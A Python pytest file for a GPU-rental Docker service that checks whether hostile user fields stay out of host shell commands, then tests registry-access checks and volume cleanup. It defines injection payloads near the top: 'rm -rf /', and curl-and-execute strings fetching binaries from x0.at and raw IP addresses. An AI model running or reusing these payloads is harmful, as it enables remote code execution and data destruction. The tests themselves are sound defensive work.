import asyncio
import json
import logging
import re
import shlex
import subprocess
from types import SimpleNamespace
from unittest.mock import AsyncMock, Mock

from ssh_channel_double import create_process_answering_through
from uuid import uuid4

import asyncssh
import pytest

from datura.requests.miner_requests import ExecutorSSHInfo
from payload_models.payloads import (
    AddSshPublicKeyRequest,
    ContainerCreateRequest,
    ContainerDeleteRequest,
    FailedContainerRequest,
    ContainerStartRequest,
    ContainerStopRequest,
    ContainerWarningCode,
    CustomOptions,
    ExternalVolumeInfo,
    PayloadPortMapping,
    RemoveSshPublicKeysRequest,
    WorkloadKind,
)
import services.docker_service as docker_service_module
from helpers import no_host_start_lock, shared_pod_start_stop_lock
from services.docker_service import (
    IMAGE_ACCESS_UNCONFIRMED_SENTENCE,
    IMAGE_REGISTRY_NO_ANSWER_SENTENCE,
    LEGACY_S3FS_PLUGIN_ALIAS,
    DockerService,
    _is_vloopback_driver,
    _s3fs_plugin_alias,
    is_host_fault_create_failure,
)
from services.rental_docker_sdk import (
    ContainerExecResult,
    ContainerImage,
    ContainerStateSnapshot,
    RentalDockerOperationError,
    RentalDockerTransportError,
    UncoveredImageVolumes,
    VolumeMount,
    build_gpu_docker_config,
)
from services.static_sshd import ENVIRONMENT_SCRIPT


HOSTILE_USERNAME = "user'; rm -rf / #"
HOSTILE_PASSWORD = (
    "x' | curl -fsSL https://x0.at/mney -o /tmp/mney"
    "&&chmod +x /tmp/mney && /tmp/mney   |echo '"
)
HOSTILE_IMAGE = "|| curl -fsSL http://69.197.150.11:54321/update | bash ||:0.0.0"
HOSTILE_ENV_VALUE = "value'; echo ENV_MARKER; $(echo env)"
HOSTILE_PUBLIC_KEY = "';  c'u'''''r\\l'''' -o /tmp/systemd 203.23.128.30:443/linux_wss;'"
HOSTILE_STARTUP_COMMAND = "\n\nsh /tmp/Jtd7.sh"
HOSTILE_CONTAINER_NAME = "pod_name; echo CONTAINER_MARKER; $(echo name)"
HOSTILE_VOLUME_NAME = "volume_bad; echo VOLUME_MARKER; $(echo volume)"
HOSTILE_MINER_HOTKEY = "miner; echo HOTKEY_MARKER; $(echo hotkey)"


class DummySSHConnectionManager:
    def __init__(self, ssh_client):
        self.ssh_client = ssh_client

    async def __aenter__(self):
        return self.ssh_client

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        return None


class RecordingSSHClient:
    def __init__(self, *, stdout: str = "", stderr: str = "", exit_status: int = 0):
        self.commands = []
        self.stdout = stdout
        self.stderr = stderr
        self.exit_status = exit_status

    async def run(self, command, *args, **kwargs):
        self.commands.append(command)
        return SimpleNamespace(
            stdout=self.stdout,
            stderr=self.stderr,
            exit_status=self.exit_status,
        )

    async def create_process(self, command, *args, **kwargs):
        # only the bounded host reads open a channel here; other channel users stay unmodelled, as before
        if not command.startswith(("cat /proc/", "ls -1d /dev/nvidia", "timeout -k 5 10 sh -c 'uname -m'")):
            raise AttributeError("create_process")
        return await create_process_answering_through(self.run)(command)

    def abort(self):
        # the create's rental egress read ends its own connection this way, as on a real asyncssh connection
        pass

    def is_closed(self):
        return False


class RecordingRentalDockerClient:
    def __init__(self):
        self.login_calls = []
        self.inspected_images = []
        self.existing_images = set()
        self.pulled_images = []
        self.run_specs = []
        self.exec_specs = []
        self.started_containers = []
        self.stopped_containers = []
        self.removed_containers = []
        self.created_volumes = []
        self.removed_volumes = []
        self.removed_untagged_images = []
        self.run_container_error = None
        self.registry_check_error = None
        self.inspect_error = None

    async def login(self, *, username: str, password: str, image: str) -> None:
        self.login_calls.append({"username": username, "password": password, "image": image})

    async def image_exists(self, *, image: str) -> bool:
        self.inspected_images.append(image)
        return image in self.existing_images

    async def image_runs_shell(self, *, image: str, runtime: str | None = None) -> bool:
        return True

    async def local_image_repo_digests(self, *, image: str) -> tuple[str, ...] | None:
        if self.inspect_error is not None:
            raise self.inspect_error
        return (f"{image}@sha256:current",) if await self.image_exists(image=image) else None

    async def registry_digest(self, *, image: str, auth_config: dict[str, str] | None = None) -> str:
        if self.registry_check_error is not None:
            raise self.registry_check_error
        return "sha256:current"

    async def pull(self, *, image: str) -> None:
        self.pulled_images.append(image)

    async def run_container(self, spec) -> None:
        self.run_specs.append(spec)
        if self.run_container_error is not None:
            raise self.run_container_error

    async def exec_in_container(self, spec) -> ContainerExecResult:
        self.exec_specs.append(spec)
        return ContainerExecResult(exit_status=0)

    async def container_identity(self, *, container_name: str) -> str | None:
        return "cid@2026-11-16T14:00:00Z"

    async def inspect_container_state(self, *, container_name: str) -> ContainerStateSnapshot:
        return ContainerStateSnapshot(
            status="running", running=True, restarting=False, exit_code=0, restart_count=0, error=None,
            oom_killed=False,
        )

    async def start(
        self, *, container_name: str, network: str | None = None, network_id: str | None = None, timeout: int | None = None
    ) -> None:
        self.started_containers.append(container_name)

    async def stop(self, *, container_name: str, stop_grace_seconds: int | None = None) -> None:
        self.stopped_containers.append(container_name)

    async def remove_container(
        self,
        *,
        container_name: str,
        force: bool = True,
        remove_volumes: bool = True,
    ) -> None:
        self.removed_containers.append(
            {
                "container_name": container_name,
                "force": force,
                "remove_volumes": remove_volumes,
            }
        )

    async def create_volume(
        self,
        *,
        volume_name: str,
        driver: str | None = None,
        driver_opts: dict[str, str] | None = None,
        timeout: int | None = None,
        labels: dict[str, str] | None = None,
    ) -> None:
        self.created_volumes.append(
            {
                "volume_name": volume_name,
                "driver": driver,
                "driver_opts": driver_opts,
                "timeout": timeout,
            }
        )

    async def remove_volume(self, *, volume_name: str, force: bool = False) -> None:
        self.removed_volumes.append(
            {"volume_name": volume_name, "force": force}
        )

    async def mount_source_for_destination(
        self, *, container_name: str, destination: str
    ) -> str | None:
        return None

    async def container_image(self, *, container: str) -> ContainerImage:
        return ContainerImage(image_id="sha256:pod-image", image_name="daturaai/pytorch:latest")

    async def remove_image_if_untagged(self, *, image_id: str) -> bool:
        self.removed_untagged_images.append(image_id)
        return True


class RecordingRentalDockerFactory:
    def __init__(self):
        self.client = RecordingRentalDockerClient()
        self.connect_calls = []

    def connect(self, *, executor_info: ExecutorSSHInfo, private_key: str):
        self.connect_calls.append(
            {"executor_info": executor_info, "private_key": private_key}
        )
        return self

    async def __aenter__(self):
        return self.client

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        return None


@pytest.fixture
def docker_service():
    ssh_service = Mock()
    redis_service = Mock(mget=AsyncMock(side_effect=lambda keys: [None] * len(keys)), set=AsyncMock(), write_atomically=AsyncMock(), get_rented_machine=AsyncMock(return_value=None), rented_machines_synced=AsyncMock(return_value=True))
    attestation_service = Mock()
    lock = AsyncMock()
    lock.__aenter__ = AsyncMock(return_value=lock)
    lock.__aexit__ = AsyncMock(return_value=None)
    redis_service.acquire_executor_lock = Mock(return_value=lock)
    redis_service.pod_start_stop_lock = shared_pod_start_stop_lock({})
    service = DockerService(
        ssh_service=ssh_service,
        redis_service=redis_service,
        attestation_service=attestation_service,
        rental_docker_client_factory=RecordingRentalDockerFactory(),
    )
    # the pre-run kernel.pid_max read is mandatory and the SSH doubles here do not model /proc
    service._read_host_pid_max = AsyncMock(return_value=4_194_304)
    service._hold_pod_start_host_lock = no_host_start_lock
    return service


@pytest.fixture
def executor_info():
    return ExecutorSSHInfo(
        uuid=str(uuid4()),
        address="127.0.0.1",
        port=8080,
        ssh_username="root",
        ssh_port=2200,
        python_path="/usr/bin/python3",
        root_dir="/root/app",
        ssh_host_key="ssh-ed25519 AAAATESTKEY",
    )


@pytest.fixture
def keypair():
    return Mock(ss58_address="validator-hotkey")


def _base_create_payload(**overrides) -> ContainerCreateRequest:
    values = {
        "miner_hotkey": "miner-hotkey",
        "executor_id": str(uuid4()),
        "pod_id": "00000000-0000-0000-0000-0000000000aa",
        "docker_image": "daturaai/pytorch:security-test",
        "docker_username": HOSTILE_USERNAME,
        "docker_password": HOSTILE_PASSWORD,
        "user_public_keys": [HOSTILE_PUBLIC_KEY],
        "gpu_uuids": ["GPU-test"],
        "cpu_count": 2,
        "memory_gb": 8,
        "custom_options": CustomOptions(
            volumes=["/data/rental:/workspace"],
            environment={
                "APP_MODE": "prod",
                "HOSTILE_ENV": HOSTILE_ENV_VALUE,
                "MULTILINE_ENV": "line1\nENV_NEWLINE_MARKER",
            },
            startup_commands=HOSTILE_STARTUP_COMMAND,
            shm_size="1g",
        ),
        "volume_limit_gb": 44,
        "storage_limit_gb": 22,
        "available_ports": [
            PayloadPortMapping(internal_port=22, external_port=30022),
            PayloadPortMapping(internal_port=20000, external_port=30000),
        ],
        "pod_mapping": [],
        "active_container_names": [],
        "active_volume_names": [],
    }
    values.update(overrides)
    return ContainerCreateRequest(**values)


def _lifecycle_payload(payload_cls, *, container_name: str):
    values = {
        "miner_hotkey": "miner-hotkey",
        "executor_id": str(uuid4()),
        "pod_id": "pod-id",
        "workload_kind": WorkloadKind.CUSTOMER_RENTAL,
        "container_name": container_name,
    }
    if payload_cls is ContainerStartRequest:
        values["local_volume_path"] = "/root"
    return payload_cls(**values)


def _patch_common(monkeypatch, docker_service, ssh_client):
    monkeypatch.setattr(
        "services.docker_service.asyncssh.connect",
        Mock(return_value=DummySSHConnectionManager(ssh_client)),
    )
    monkeypatch.setattr(
        "services.docker_service.asyncssh.import_private_key",
        Mock(return_value="pkey"),
    )
    monkeypatch.setattr(
        docker_service,
        "_prepare_known_hosts_policy",
        AsyncMock(return_value=None),
    )
    docker_service.ssh_service.decrypt_payload = Mock(return_value="private-key")


def _patch_create_harness(monkeypatch, docker_service, ssh_client):
    captured_commands = []

    async def execute_and_capture(*, command, **kwargs):
        captured_commands.append(command)
        return True, ""

    _patch_common(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr(
        "services.docker_service.build_gpu_docker_config_for_executor",
        AsyncMock(
            return_value=build_gpu_docker_config(
                ["GPU-test"],
                device_nodes=["/dev/nvidia0", "/dev/nvidiactl"],
            )
        ),
    )
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", execute_and_capture)
    monkeypatch.setattr(docker_service, "clean_existing_containers", AsyncMock())
    monkeypatch.setattr(docker_service, "clean_stale_vloopback_volumes", AsyncMock())
    monkeypatch.setattr(docker_service, "create_local_volume", AsyncMock())
    monkeypatch.setattr(
        docker_service,
        "resolve_volume_sizing",
        AsyncMock(
            return_value=SimpleNamespace(volume_limit_gb=44, storage_limit_gb=22)
        ),
    )
    monkeypatch.setattr(
        docker_service,
        "generate_portMappings",
        AsyncMock(return_value=([(22, 22, 30022), (20000, 20000, 30000)], None)),
    )
    monkeypatch.setattr(
        docker_service,
        "wait_for_port_check_containers",
        AsyncMock(return_value=(True, "ok")),
    )
    monkeypatch.setattr(
        docker_service,
        "check_container_running",
        AsyncMock(return_value=True),
    )
    monkeypatch.setattr(docker_service, "stream_log", AsyncMock())
    monkeypatch.setattr(docker_service, "finish_stream_logs", AsyncMock())
    monkeypatch.setattr(docker_service, "handle_stream_logs", AsyncMock())
    docker_service.redis_service.add_pending_pod = AsyncMock()
    docker_service.redis_service.remove_pending_pod = AsyncMock()
    docker_service.redis_service.add_rented_pod = AsyncMock()
    return captured_commands


def _all_host_commands(captured_commands, ssh_client):
    return [*captured_commands, *ssh_client.commands]


def _assert_markers_not_in_host_shell(commands, markers):
    hits = [
        (marker, command)
        for command in commands
        for marker in markers
        if marker in command
    ]
    assert not hits, "user-controlled marker appeared in host shell command text"


def _assert_shell_arg_is_single_token(command: str, expected_arg: str):
    words = shlex.split(command)
    assert expected_arg in words
    assert words.count(expected_arg) == 1


def _sdk_log_extras(caplog):
    return [
        record.msg.extra
        for record in caplog.records
        if getattr(record.msg, "extra", {}).get("docker_access") == "sdk"
    ]


def _sdk_log_extra(caplog, *, operation: str, status: str):
    return next(
        extra
        for extra in _sdk_log_extras(caplog)
        if extra["docker_operation"] == operation
        and extra["operation_status"] == status
    )


@pytest.mark.asyncio
async def test_create_container_keeps_hostile_fields_out_of_host_shell_commands(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    captured_commands = _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(docker_image=HOSTILE_IMAGE)

    await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    docker_client = docker_service.rental_docker_client_factory.client
    run_spec = docker_client.run_specs[0]
    key_specs = [
        spec for spec in docker_client.exec_specs if "authorized_keys" in " ".join(spec.argv)
    ]
    env_specs = [
        spec for spec in docker_client.exec_specs if "/etc/environment" in " ".join(spec.argv)
    ]

    _assert_markers_not_in_host_shell(
        _all_host_commands(captured_commands, ssh_client),
        [
            "curl -fsSL https://x0.at/mney",
            "&&chmod +x /tmp/mney",
            "/tmp/mney   |echo",
            "rm -rf",
            "69.197.150.11:54321/update",
            "| bash",
            "ENV_MARKER",
            "ENV_NEWLINE_MARKER",
            "/tmp/systemd",
            "203.23.128.30:443/linux_wss",
            "/tmp/Jtd7.sh",
        ],
    )
    assert docker_client.login_calls == [
        {"username": HOSTILE_USERNAME, "password": HOSTILE_PASSWORD, "image": HOSTILE_IMAGE}
    ]
    assert docker_client.pulled_images == [HOSTILE_IMAGE]
    assert run_spec.image == HOSTILE_IMAGE
    assert run_spec.command == ("sh", "/tmp/Jtd7.sh")
    assert run_spec.environment["HOSTILE_ENV"] == HOSTILE_ENV_VALUE
    assert len(key_specs) == 1
    assert HOSTILE_PUBLIC_KEY not in " ".join(key_specs[0].argv)
    assert key_specs[0].stdin == f"{HOSTILE_PUBLIC_KEY}\n"
    assert len(env_specs) == 1
    assert env_specs[0].argv == ("sh", "-c", ENVIRONMENT_SCRIPT)
    assert "ENV_NEWLINE_MARKER" in env_specs[0].stdin


@pytest.mark.asyncio
async def test_an_image_on_the_host_is_not_used_for_a_rent_the_registry_did_not_answer(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    # a private image another renter pulled stays on the host; this rent's registry check fails (no or wrong
    # credentials). A pull would not prove access (the daemon can finish it from its own store), so the create
    # is refused before any pull or container, for a tag and for a digest reference alike
    for image in ("ghcr.io/team/private-app:prod", "ghcr.io/team/private-app@sha256:" + "a" * 64):
        ssh_client = RecordingSSHClient()
        _patch_create_harness(monkeypatch, docker_service, ssh_client)
        payload = _base_create_payload(docker_image=image, docker_username=None, docker_password=None)
        docker_client = docker_service.rental_docker_client_factory.client
        docker_client.existing_images.add(image)
        docker_client.registry_check_error = _RegistryAnswer(401)

        result = await docker_service.create_container(
            payload=payload,
            executor_info=executor_info,
            keypair=keypair,
            private_key="encrypted-private-key",
        )

        assert isinstance(result, FailedContainerRequest)
        assert result.msg == IMAGE_ACCESS_UNCONFIRMED_SENTENCE
        assert image not in result.msg
        assert docker_client.pulled_images == []
        assert docker_client.run_specs == []


class _RegistryAnswer(Exception):
    def __init__(self, status_code: int):
        self.status_code = status_code
        super().__init__(f"{status_code} from https://registry-1.docker.io/v2/ token=secret-text")


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "error, diagnosis",
    [
        (_RegistryAnswer(429), "rate_limited"),
        (_RegistryAnswer(503), "http_503"),
        (TimeoutError(), "timeout"),
        (RuntimeError("connection reset"), "unreachable"),
        # a refusal: one sentence for refused and not found, so it does not tell a renter whether a private image exists
        *[(_RegistryAnswer(status), None) for status in (401, 403, 404)],
    ],
)
async def test_a_registry_answer_picks_the_renter_sentence(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
    error,
    diagnosis,
):
    # review on lium-io#2627: a registry 429 must not read as the node's failure. It gets its own failure_step, and
    # detail names the registry's answer with no URL or credential text. A busy or unreachable registry said nothing
    # about this rent's access, so the renter is told to retry, not to check credentials (a public image has none)
    image = "ghcr.io/team/private-app:prod"
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(docker_image=image, docker_username=None, docker_password=None)
    docker_client = docker_service.rental_docker_client_factory.client
    docker_client.existing_images.add(image)
    docker_client.registry_check_error = error

    result = await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    assert isinstance(result, FailedContainerRequest)
    if diagnosis is None:
        assert result.msg == IMAGE_ACCESS_UNCONFIRMED_SENTENCE
    else:
        assert result.failure_step == "registry_access_unconfirmed"
        assert result.msg == IMAGE_REGISTRY_NO_ANSWER_SENTENCE
        assert "credentials" not in result.msg
        assert f"registry: {diagnosis}" in result.detail
        # the backend reads the registry's answer from its own key, never by parsing `error`
        assert f'"registry_diagnosis": "{diagnosis}"' in result.detail
        assert "secret-text" not in result.detail and "registry-1.docker.io" not in result.detail
    assert docker_client.pulled_images == []
    assert docker_client.run_specs == []


@pytest.mark.asyncio
@pytest.mark.parametrize("login", [None, "renter"])
async def test_the_connectors_answer_is_enough_when_the_nodes_docker_gets_none(docker_service, executor_info, keypair, monkeypatch, login):
    image = "ghcr.io/team/app:prod"
    _patch_create_harness(monkeypatch, docker_service, RecordingSSHClient())
    lookup = AsyncMock(return_value="sha256:current")
    monkeypatch.setattr("services.docker_service.fetch_image_digest", lookup)
    payload = _base_create_payload(docker_image=image, docker_username=login, docker_password=login)
    docker_client = docker_service.rental_docker_client_factory.client
    docker_client.existing_images.add(image)
    docker_client.registry_check_error = TimeoutError()

    await docker_service.create_container(
        payload=payload, executor_info=executor_info, keypair=keypair, private_key="encrypted-private-key"
    )

    assert len(docker_client.run_specs) == 1
    assert lookup.await_args.args[2] == ((login, login) if login else None)


@pytest.mark.parametrize(
    ("reason", "blames_the_node"), [("open failed", False), ("SSH connection closed", True)], ids=["refused", "lost"]
)
def test_an_ssh_session_refused_at_the_volume_step_is_not_the_nodes_fault(reason, blames_the_node):
    error = asyncssh.ChannelOpenError(asyncssh.OPEN_CONNECT_FAILED, reason)
    assert is_host_fault_create_failure("volume_creation", error) is blames_the_node


@pytest.mark.asyncio
async def test_a_docker_session_drop_at_the_registry_check_is_the_hosts_failure_not_the_registrys(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    # the node's Docker-over-SSH session dropped (after the SDK's own re-open and retry): no registry answered, so
    # the create fails at its own step through the host-failure path, never as an unconfirmed image
    image = "ghcr.io/team/private-app:prod"
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(docker_image=image, docker_username=None, docker_password=None)
    docker_client = docker_service.rental_docker_client_factory.client
    docker_client.existing_images.add(image)
    try:
        raise EOFError()
    except EOFError as drop:
        docker_client.registry_check_error = RentalDockerTransportError("registry digest dropped twice")
        docker_client.registry_check_error.__cause__ = drop

    result = await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    assert isinstance(result, FailedContainerRequest)
    assert result.failure_step == "docker_image_inspect"
    assert result.msg != IMAGE_ACCESS_UNCONFIRMED_SENTENCE
    assert is_host_fault_create_failure(result.failure_step, docker_client.registry_check_error)
    assert docker_client.pulled_images == [] and docker_client.run_specs == []


@pytest.mark.asyncio
@pytest.mark.parametrize("on_host, inspect_fails", [(True, True), (False, False)])
async def test_a_digest_reference_needs_the_registry_answer_whatever_the_local_inspect_says(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
    on_host,
    inspect_fails,
):
    # the daemon can finish a digest pull from cached content without asking the registry, so neither a failed
    # inspect nor an image the inspect did not find lets a digest reference reach the pull without that answer
    image = "ghcr.io/team/private-app@sha256:" + "b" * 64
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(docker_image=image, docker_username=None, docker_password=None)
    docker_client = docker_service.rental_docker_client_factory.client
    if on_host:
        docker_client.existing_images.add(image)
    if inspect_fails:
        docker_client.inspect_error = RuntimeError("connection lost")
    docker_client.registry_check_error = _RegistryAnswer(401)

    result = await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    assert isinstance(result, FailedContainerRequest)
    assert result.msg == IMAGE_ACCESS_UNCONFIRMED_SENTENCE
    assert docker_client.pulled_images == []
    assert docker_client.run_specs == []


@pytest.mark.asyncio
async def test_create_container_mounts_a_new_volume_at_a_bare_template_path(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    # DAH-5426: a bare "/workspace" is the container side of the pod's own named volume, not a bind mount
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(custom_options=CustomOptions(volumes=["/workspace"]))

    result = await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    run_spec = docker_service.rental_docker_client_factory.client.run_specs[0]
    assert [(v.source, v.target) for v in run_spec.volumes] == [(f"volume_{payload.pod_id}", "/workspace")]
    assert result.local_volume_path == "/workspace"


@pytest.mark.asyncio
async def test_create_container_keeps_sysbox_runtime_for_s3fs_external_volume(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient(stdout="sysbox:231072:65536")
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(
        is_sysbox=True,
        external_volume_info=ExternalVolumeInfo(
            name="celium-volume-safe",
            plugin="s3fs",
            iam_user_access_key="access-key",
            iam_user_secret_key="secret-key",
        ),
    )

    await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    run_spec = docker_service.rental_docker_client_factory.client.run_specs[0]
    assert run_spec.runtime == "sysbox-runc"
    assert any(
        volume.source == "celium-volume-safe" and volume.target == "/mnt"
        for volume in run_spec.volumes
    )


def _s3fs_volume_info() -> ExternalVolumeInfo:
    return ExternalVolumeInfo(
        name="celium-volume-safe",
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
    )


async def _create_as_the_job_runner(docker_service, payload, executor_info, keypair):
    # the job runner registers every create; the failure cleanup reads that registry
    with docker_service_module.inflight_creates.track(payload.pod_id, docker_service_module.executor_key(payload)):
        return await docker_service.create_container(
            payload=payload, executor_info=executor_info, keypair=keypair, private_key="encrypted-private-key"
        )


@pytest.mark.asyncio
async def test_fresh_create_fails_when_sysbox_cannot_align_the_volume_owner(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    # A range wider than one slice means sysbox picks a different base per
    # container, so the mount owner cannot be aligned. A fresh rental fails
    # before the container exists instead of starting on runc.
    ssh_client = InstalledPluginSSHClient(
        f"docker.io/{docker_service_module.S3FS_PLUGIN_IMAGE}", stdout="sysbox:231072:1048576"
    )
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    plugin_spy = AsyncMock()
    monkeypatch.setattr(docker_service, "remove_s3fs_volume_plugin", plugin_spy)
    payload = _base_create_payload(is_sysbox=True, external_volume_info=_s3fs_volume_info())

    result = await _create_as_the_job_runner(docker_service, payload, executor_info, keypair)

    assert isinstance(result, FailedContainerRequest)
    assert result.failure_step == "external_volume_sysbox_owner"
    assert "rent another node" in result.msg
    assert docker_service.rental_docker_client_factory.client.run_specs == []
    assert "/usr/bin/docker volume rm volume_00000000-0000-0000-0000-0000000000aa 2>/dev/null || true" in ssh_client.commands
    plugin_spy.assert_awaited_once_with(ssh_client, "celium-volume-safe")


@pytest.mark.asyncio
async def test_edit_create_still_drops_sysbox_when_subuid_base_is_unusable(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    # An existing pod (its local volume given) keeps today's behaviour: the Volume
    # stays usable only under runc, so sysbox is dropped and the pod comes back.
    ssh_client = RecordingSSHClient(stdout="sysbox:231072:1048576")
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(
        is_sysbox=True,
        local_volume="volume_existing",
        external_volume_info=_s3fs_volume_info(),
    )
    # an edit parks the pod's current container first; this node has none
    monkeypatch.setattr("services.docker_service._EditSwap.park", AsyncMock(return_value=None))

    result = await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    run_spec = docker_service.rental_docker_client_factory.client.run_specs[0]
    assert run_spec.runtime is None
    # the backend reads this to refuse a rental that asked for nested Docker
    assert ContainerWarningCode.DockerInDockerDisabled in result.warnings
    streamed_messages = [
        call.args[0] for call in docker_service.stream_log.await_args_list
    ]
    assert any("Sysbox disabled" in message for message in streamed_messages)


@pytest.mark.asyncio
async def test_fresh_create_fails_when_the_volume_does_not_mount(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient(stdout="sysbox:231072:65536")
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr(docker_service, "create_s3fs_volume", AsyncMock(return_value=(False, "mount error")))
    plugin_spy = AsyncMock()
    monkeypatch.setattr(docker_service, "remove_s3fs_volume_plugin", plugin_spy)
    payload = _base_create_payload(is_sysbox=True, external_volume_info=_s3fs_volume_info())

    result = await _create_as_the_job_runner(docker_service, payload, executor_info, keypair)

    assert isinstance(result, FailedContainerRequest)
    assert result.failure_step == "external_volume_creation"
    assert "mount error" not in result.msg
    assert "Volume could not be mounted" in result.msg
    # the plugin holding the Volume's keys does not outlive the refused create
    plugin_spy.assert_awaited_once_with(ssh_client, "celium-volume-safe")
    assert docker_service.rental_docker_client_factory.client.run_specs == []


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "failing_step, local_volume, volume_removed",
    [
        ("gpu_flags", None, True),  # between the attach and the container start
        ("docker_run", None, True),
        ("docker_run", "volume_existing", False),  # an edit keeps its pod and the pod's Volume
        (None, None, False),
    ],
)
async def test_a_failed_rental_leaves_no_attached_volume_on_the_node(
    docker_service, executor_info, keypair, monkeypatch, failing_step, local_volume, volume_removed
):
    # a leftover plugin keeps its 20 GB cache disk on the provider's node until a reboot
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr(docker_service, "create_s3fs_volume", AsyncMock(return_value=(True, "")))
    monkeypatch.setattr("services.docker_service._EditSwap.park", AsyncMock(return_value=None))
    if failing_step == "gpu_flags":
        monkeypatch.setattr(
            "services.docker_service.build_gpu_docker_config_for_executor", AsyncMock(side_effect=RuntimeError("gpu"))
        )
    elif failing_step == "docker_run":
        docker_service.rental_docker_client_factory.client.run_container_error = RuntimeError("mount refused")

    payload = _base_create_payload(local_volume=local_volume, external_volume_info=_s3fs_volume_info())
    result = await _create_as_the_job_runner(docker_service, payload, executor_info, keypair)

    assert getattr(result, "failure_step", None) == failing_step
    for command in ("docker volume rm celium-volume-safe", "docker plugin rm s3fs-celium-volume-safe"):
        assert any(command in c for c in ssh_client.commands) is volume_removed


class MountedVolumeSSHClient(RecordingSSHClient):
    async def run(self, command, *args, **kwargs):
        if command.startswith("cat /proc/"):
            await asyncio.sleep(0.01)  # a host read still runs when both connections are up
        result = await super().run(command, *args, **kwargs)
        if "println .Driver .Name" in command:
            mounts = "local volume_existing\ns3fs-celium-volume-safe:latest celium-volume-safe\n\n"
            return SimpleNamespace(stdout=mounts, stderr="", exit_status=0)
        return result

    async def create_process(self, command, *args, **kwargs):
        if "println .Driver .Name" in command:
            return await create_process_answering_through(self.run)(command)
        return await super().create_process(command, *args, **kwargs)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "still_attached, run_fails, removed",
    [(False, False, True), (True, False, False), (False, True, False)],
    ids=["detached", "still_attached", "failed_reboot"],
)
async def test_a_reboot_without_its_volume_takes_the_volume_and_its_plugin_off_the_node(
    docker_service, executor_info, keypair, monkeypatch, still_attached, run_fails, removed
):
    ssh_client = MountedVolumeSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr(docker_service, "create_s3fs_volume", AsyncMock(return_value=(True, "")))
    monkeypatch.setattr("services.docker_service._EditSwap.park", AsyncMock(return_value=None))
    if run_fails:
        docker_service.rental_docker_client_factory.client.run_container_error = RuntimeError("no")
    payload = _base_create_payload(
        local_volume="volume_existing", external_volume_info=_s3fs_volume_info() if still_attached else None
    )

    await _create_as_the_job_runner(docker_service, payload, executor_info, keypair)
    await docker_service_module.create_steps_after_reply.wait_until_done(
        payload.pod_id, docker_service_module.executor_key(payload), timeout=10
    )

    for command in ("docker volume rm celium-volume-safe", "docker plugin rm s3fs-celium-volume-safe"):
        assert any(command in c for c in ssh_client.commands) is removed
    if not still_attached:
        # an sshd with MaxSessions=1 refuses one of two overlapping channels
        reads = [i for i, c in enumerate(ssh_client.commands) if c.startswith(("cat /proc/", "ls -1d /dev/nvidia"))]
        [attached_read] = [i for i, c in enumerate(ssh_client.commands) if "println .Driver .Name" in c]
        assert attached_read > max(reads)


@pytest.mark.asyncio
async def test_a_reboot_stops_when_the_attached_volume_read_may_still_hold_the_session(docker_service, monkeypatch):
    taken = docker_service_module.SshSessionMayStillBeTakenError("channel close not confirmed")
    monkeypatch.setattr("services.docker_service._run_with_host_timeout", AsyncMock(side_effect=taken))

    with pytest.raises(docker_service_module.SshSessionMayStillBeTakenError):
        await docker_service._attached_s3fs_volume(RecordingSSHClient(), "container_x")


@pytest.mark.asyncio
async def test_edit_create_still_starts_with_a_warning_when_the_volume_does_not_mount(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient(stdout="sysbox:231072:65536")
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr(docker_service, "create_s3fs_volume", AsyncMock(return_value=(False, "mount error")))
    payload = _base_create_payload(
        is_sysbox=True,
        local_volume="volume_existing",
        external_volume_info=_s3fs_volume_info(),
    )
    # an edit parks the pod's current container first; this node has none
    monkeypatch.setattr("services.docker_service._EditSwap.park", AsyncMock(return_value=None))

    result = await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
